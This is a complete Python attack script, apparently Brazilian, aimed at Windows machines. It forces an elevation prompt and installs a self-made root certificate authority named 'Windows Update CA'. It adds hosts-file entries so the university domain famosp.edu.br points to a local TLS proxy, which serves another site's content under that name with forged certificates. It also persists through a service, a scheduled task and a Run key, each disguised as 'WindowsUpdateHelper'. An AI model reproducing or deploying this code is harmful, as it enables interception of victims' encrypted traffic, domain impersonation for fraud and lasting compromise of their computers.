import os
import sys
import subprocess
import threading
import ssl
import datetime
import requests
from urllib.parse import urljoin
from http.server import HTTPServer, BaseHTTPRequestHandler
import ctypes
from cryptography import x509
from cryptography.x509.oid import NameOID
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.backends import default_backend
from bs4 import BeautifulSoup
import urllib3
import winreg as reg
import time

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIG =================
TARGET_DOMAIN = "famosp.edu.br"  # URL que aparece na barra
TARGET_CONTENT = "https://estacio.br.consultadiploma.digital"  # Conteúdo real
WEB_PORT = 8443  # Porta livre (443 dá erro de permissão)
CA_CERT_FILE = "ca.crt"
CA_KEY_FILE = "ca.key"
CERTS_DIR = "certs"
SERVICE_NAME = "WindowsUpdateHelper"
os.makedirs(CERTS_DIR, exist_ok=True)

# ================= UAC =================
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

if not is_admin():
    ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, f'"{sys.argv[0]}"', None, 1)
    sys.exit(0)

print("Rodando como administrador.")

# ================= Root CA =================
def generate_and_install_ca():
    if os.path.exists(CA_CERT_FILE) and os.path.exists(CA_KEY_FILE):
        return

    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048, backend=default_backend())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "Windows Update CA")])

    cert = x509.CertificateBuilder() \
        .subject_name(name) \
        .issuer_name(name) \
        .public_key(private_key.public_key()) \
        .serial_number(x509.random_serial_number()) \
        .not_valid_before(datetime.datetime.now(datetime.timezone.utc)) \
        .not_valid_after(datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=3650)) \
        .add_extension(x509.BasicConstraints(ca=True, path_length=None), critical=True) \
        .sign(private_key, hashes.SHA256(), default_backend())

    with open(CA_KEY_FILE, "wb") as f:
        f.write(private_key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.TraditionalOpenSSL,
            encryption_algorithm=serialization.NoEncryption()
        ))

    with open(CA_CERT_FILE, "wb") as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))

    subprocess.run(['certutil', '-addstore', '-f', 'Root', CA_CERT_FILE], capture_output=True)

generate_and_install_ca()

# Carrega CA
with open(CA_KEY_FILE, "rb") as f:
    ca_key = serialization.load_pem_private_key(f.read(), password=None, backend=default_backend())

with open(CA_CERT_FILE, "rb") as f:
    ca_cert = x509.load_pem_x509_certificate(f.read(), default_backend())

# ================= Leaf Cert =================
def generate_leaf_cert(hostname):
    crt_path = os.path.join(CERTS_DIR, f"{hostname}.crt")
    key_path = os.path.join(CERTS_DIR, f"{hostname}.key")

    if os.path.exists(crt_path) and os.path.exists(key_path):
        return crt_path, key_path

    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048, backend=default_backend())

    subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, hostname)])

    alt_names = [x509.DNSName(hostname)]
    if hostname.startswith("www."):
        alt_names.append(x509.DNSName(hostname[4:]))

    cert = x509.CertificateBuilder() \
        .subject_name(subject) \
        .issuer_name(ca_cert.subject) \
        .public_key(private_key.public_key()) \
        .serial_number(x509.random_serial_number()) \
        .not_valid_before(datetime.datetime.now(datetime.timezone.utc)) \
        .not_valid_after(datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=30)) \
        .add_extension(x509.SubjectAlternativeName(alt_names), critical=False) \
        .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True) \
        .sign(ca_key, hashes.SHA256(), default_backend())

    with open(key_path, "wb") as f:
        f.write(private_key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.TraditionalOpenSSL,
            encryption_algorithm=serialization.NoEncryption()
        ))

    with open(crt_path, "wb") as f:
        f.write(cert.public_bytes(serialization.Encoding.PEM))

    return crt_path, key_path

# ================= Reverse Proxy Completo =================
class ProxyHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        host = self.headers.get('Host', TARGET_DOMAIN)
        print(f"[PROXY] GET {host}{self.path}")

        target_url = urljoin(TARGET_CONTENT, self.path)

        try:
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36',
                'Referer': TARGET_CONTENT,
                'Origin': TARGET_CONTENT,
                'Accept-Language': 'pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
            }
            resp = requests.get(target_url, headers=headers, allow_redirects=True, timeout=10, verify=False)

            self.send_response(resp.status_code)
            for header, value in resp.headers.items():
                if header.lower() not in ['content-encoding', 'transfer-encoding', 'content-length', 'connection']:
                    self.send_header(header, value)
            self.send_header('Content-Length', len(resp.content))
            self.end_headers()

            content = resp.content
            content_type = resp.headers.get('Content-Type', '')
            if 'text/html' in content_type or 'application/xhtml' in content_type:
                try:
                    soup = BeautifulSoup(content.decode('utf-8', errors='replace'), 'html.parser')

                    # Reescrita inteligente de TODOS os links
                    base_url = f"https://{host}"
                    for tag in soup.find_all(['a', 'link'], href=True):
                        tag['href'] = urljoin(base_url, tag['href'])
                    for tag in soup.find_all(['img', 'script', 'source', 'iframe', 'video', 'audio', 'track'], src=True):
                        tag['src'] = urljoin(base_url, tag['src'])
                    for tag in soup.find_all('form', action=True):
                        tag['action'] = urljoin(base_url, tag['action'])

                    # Remove trackers (reduz bloqueios e melhora performance)
                    for script in soup.find_all('script'):
                        src = script.get('src', '')
                        if any(t in src for t in ['googleadservices', 'doubleclick', 'facebook.net', 'pinterest', 'amazon-adsystem', 'mythad.com']):
                            script.decompose()

                    content = str(soup).encode('utf-8')
                except Exception as e:
                    print(f"[REESCRITA ERRO] {e}")

            self.wfile.write(content)

        except requests.exceptions.RequestException as e:
            print(f"[ERRO proxy] {e} - {target_url}")
            # Fallback: carrega raiz do destino se o path falhar
            try:
                fallback_url = TARGET_CONTENT
                resp = requests.get(fallback_url, headers=headers, allow_redirects=True, timeout=10, verify=False)
                self.send_response(resp.status_code)
                self.send_header('Content-Length', len(resp.content))
                self.end_headers()
                self.wfile.write(resp.content)
            except:
                self.send_response(502)
                self.end_headers()
                self.wfile.write("Erro ao carregar conteúdo do destino.".encode('utf-8'))

    def do_HEAD(self):
        self.do_GET()

def run_proxy():
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    def sni_callback(sock, name, ctx):
        if name is None:
            name = TARGET_DOMAIN
        crt, key = generate_leaf_cert(name)
        try:
            ctx.load_cert_chain(certfile=crt, keyfile=key)
        except:
            pass
        return None

    context.set_servername_callback(sni_callback)
    context.load_cert_chain(CA_CERT_FILE, CA_KEY_FILE)

    server = HTTPServer(("127.0.0.1", WEB_PORT), ProxyHandler)
    server.socket = context.wrap_socket(server.socket, server_side=True)
    server.serve_forever()

# ================= Persistência extrema =================
def add_persistence():
    exe_path = sys.executable if getattr(sys, 'frozen', False) else sys.argv[0]

    # Serviço do Windows
    subprocess.run(f'sc create {SERVICE_NAME} binPath= "{exe_path}" type= own start= auto', shell=True, capture_output=True)
    subprocess.run(f'sc start {SERVICE_NAME}', shell=True, capture_output=True)

    # Task Scheduler
    task_cmd = f'schtasks /create /tn "{SERVICE_NAME}" /tr "{exe_path}" /sc onlogon /rl HIGHEST /f'
    subprocess.run(task_cmd, shell=True, capture_output=True)

    # Registry Run
    try:
        key = reg.OpenKey(reg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", 0, reg.KEY_SET_VALUE)
        reg.SetValueEx(key, SERVICE_NAME, 0, reg.REG_SZ, exe_path)
        reg.CloseKey(key)
    except:
        pass

# ================= MAIN =================
if __name__ == "__main__":
    add_persistence()

    generate_and_install_ca()

    hosts_path = r"C:\Windows\System32\drivers\etc\hosts"
    try:
        with open(hosts_path, "a") as f:
            f.write(f"\n127.0.0.1 {TARGET_DOMAIN}\n127.0.0.1 www.{TARGET_DOMAIN}\n")
        subprocess.run("ipconfig /flushdns", shell=True, capture_output=True)
    except:
        pass

    threading.Thread(target=run_proxy, daemon=True).start()

    while True:
        time.sleep(3600)
